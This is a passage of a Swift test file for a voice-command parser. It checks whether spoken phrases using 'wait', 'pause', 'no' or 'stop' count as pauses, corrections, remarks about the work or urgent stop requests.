    for t in ["pause", "pause and then make it blue", "wait, make it blue", "wait, I want it in blue", "wait, I want you to write it again", "wait, that's the wrong file", "hold on, open Notes instead", "wait, I need to change the title", "wait, let's scroll down", "wait, I don't like that", "just a second, I am coming", "wait, not that one", "wait, my name is spelled Marta", "wait, she is called Priya", "wait, he spells it with a K", "wait, I am at the office so use that address", "wait, my address is 12 Main Street", "wait, the title should be bigger", "wait, let's make it blue", "pause, make it blue", "pause the music", "pause Spotify", "pause the video please", "wait until the page has loaded", "wait until he answers and then send it", "wait, don't use red, use blue", "write a poem", "let me read that first", "wait, let me see the next page and then close it"] { #expect(reflex.pausing(t) == nil, "\(t)") }
}

/// Behind "wait" and "no" stands a wish, or something said to somebody in the room.
@Test func whatStandsBehindWaitOrNoIsKnown() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["Wait! Close the window!", "Pause! Close it!", "Hold on, close the window", "wait, close the door", "hang on a second, close it"] { #expect(reflex.holding(t) == Holding(.pause, closesAtHome: true), "\(t)") }
    for t in ["No! Close the window!", "Oh no! Close the window!", "no no, close it", "nein, close the door"] { #expect(reflex.holding(t) == Holding(.no, closesAtHome: true), "\(t)") }
    for t in ["wait, close the tab", "pause, paste it", "Pause. He has to quit Mail", "wait, make it blue", "pause, close Safari"] { #expect(reflex.holding(t) == Holding(.pause, closesAtHome: false), "\(t)") }
    for t in ["no, make it blue", "no, close the file", "no, close the popup", "no, close the menu", "no, don't close it"] { #expect(reflex.holding(t) == Holding(.no, closesAtHome: false), "\(t)") }
    for t in ["pause the music", "pause my music now", "pause the video please", "pause Spotify", "wait", "no", "no no", "close the window", "make it blue", "note the time", "hold on a second"] { #expect(reflex.holding(t) == nil, "\(t)") }
}

/// Without a comma, as ears write it in a panic.
@Test func aStopBehindAWordAboutOthersIsHeard() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["she is wrong stop", "no not those people stop", "that's not what he wants stop", "they said no stop", "don't, you have to stop", "add nothing she is wrong stop", "Oh no she sees it stop", "no they want blue stop", "they are gone stop please"] { #expect(reflex.urgentStop(t, isFinal: true), "\(t)") }
    for t in ["add that they have to stop", "please ask Arun when they stop", "write that people should stop"] { #expect(!reflex.urgentStop(t, isFinal: true), "\(t)") }
}

/// Only a plain reason to wait is forgotten. What may be about the work is kept.
@Test func whatMayBeAboutTheWorkIsKept() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["wait, let's leave the numbers out", "wait, let's do it on Tuesday", "wait, I need to find a cheaper hotel", "wait, my son is coming with us", "wait, we should leave out her name", "wait, we should go with the red one", "wait, he is asking for the red one", "wait, I will do the title in red", "wait, I must leave out the last line", "wait, I need to add my name"] { #expect(reflex.pausing(t) == .remark, "\(t)") }
    for t in ["wait, I need to answer the phone", "wait, she is coming", "pause, I have to go", "wait, let me think", "Pause till tomorrow", "wait, there is someone at the door"] { #expect(reflex.pausing(t) == .busy, "\(t)") }
}

/// Whatever is said in a panic, a "stop" at the end counts.
@Test func aStopAtTheEndAlwaysCounts() {
    let reflex = CommandReflex(apps: testApps)
    for before in ["", "oh no ", "don't "] {
        for who in ["she", "he", "they", "those people", "it", "you", "Priya", "the wrong one"] {
            for what in ["is wrong", "sees it", "wants blue", "said no", "have to go", "must know", "should not see that", "don't want that"] {
                for end in [" stop", ", stop", " please stop"] { #expect(reflex.urgentStop(before + who + " " + what + end, isFinal: true), "\(before)\(who) \(what)\(end)") }
            }
        }
    }
}
